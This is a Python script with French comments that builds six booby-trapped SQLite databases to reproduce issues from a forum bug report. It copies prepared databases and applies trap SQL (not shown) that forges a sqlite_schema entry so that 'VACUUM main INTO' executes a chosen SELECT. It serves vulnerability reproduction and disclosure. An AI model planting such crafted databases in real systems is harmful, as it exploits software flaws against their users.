#!/usr/bin/env python3
"""Construit les bases piégées v1.db..v6.db (Issues 1–6 du rapport forum du 2026-12-01).

Usage (dans ce dossier, apres avoir cree i1.db..i6.db avec issueN_build.sql) :

  SQLITE354=/chemin/sqlite3_354 python3 mkvac.py

Chaque base vN.db = iN.db + une vue `pwn` + une ligne falsifiée de sqlite_schema :
  CREATE TABLE IF NOT EXISTS pwn AS <SELECT déclencheur de l'Issue N>
Le SELECT est execute par `VACUUM main INTO` (voir ../RAPPORT.md §1).
"""
import os
import pathlib
import shutil
import subprocess
import sys

CLI = os.environ.get("SQLITE354", "sqlite3_354")
HERE = pathlib.Path(__file__).resolve().parent

for n in range(1, 7):
    src = HERE / f"i{n}.db"
    dst = HERE / f"v{n}.db"
    trap = HERE / f"issue{n}_vacuum_trap.sql"
    if not src.exists():
        print(f"absent: {src} (lancer d'abord: {CLI} < issue{n}_build.sql)")
        continue
    shutil.copyfile(src, dst)
    r = subprocess.run([CLI, str(dst)], input=trap.read_text(), text=True,
                       capture_output=True)
    print(f"v{n}.db: rc={r.returncode} err={r.stderr.strip()[:120]}")
